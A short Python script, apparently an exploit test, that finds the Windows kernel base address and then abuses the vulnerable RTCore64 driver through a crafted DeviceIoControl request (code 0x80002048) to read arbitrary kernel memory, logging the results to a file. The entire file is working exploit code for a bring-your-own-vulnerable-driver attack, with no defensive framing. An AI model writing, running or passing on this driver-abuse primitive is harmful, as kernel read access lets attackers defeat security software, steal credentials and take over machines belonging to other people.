import ctypes, ctypes.wintypes as wt, struct
log = open("readtest.txt", "w")
def p(*a):
    s = " ".join(str(x) for x in a)
    print(s, flush=True); log.write(s + "\n"); log.flush()
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
psapi = ctypes.WinDLL("psapi")
k32.CreateFileW.restype = wt.HANDLE
psapi.EnumDeviceDrivers.argtypes = [ctypes.c_void_p, wt.DWORD, ctypes.POINTER(wt.DWORD)]
arr = (ctypes.c_void_p * 512)(); need = wt.DWORD(0)
psapi.EnumDeviceDrivers(ctypes.byref(arr), ctypes.sizeof(arr), ctypes.byref(need))
kbase = arr[0]
p("kbase", hex(kbase))
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
p("dev", h, "err", ctypes.get_last_error())
def rd(addr, size, offset=0):
    buf = (ctypes.c_ubyte * 0x1000)()
    struct.pack_into("<Q", buf, 0x08, addr)
    struct.pack_into("<I", buf, 0x14, offset)
    struct.pack_into("<I", buf, 0x18, size)
    out = wt.DWORD(0)
    ok = k32.DeviceIoControl(h, 0x80002048, buf, 0x30, buf, 0x30, ctypes.byref(out), None)
    return ok, ctypes.get_last_error(), bytes(buf[0x18:0x24]).hex()
for size in (4, 1, 2):
    p("read", size, "->", rd(kbase, size))
p("read offset", rd(kbase - 1, 4, 1))
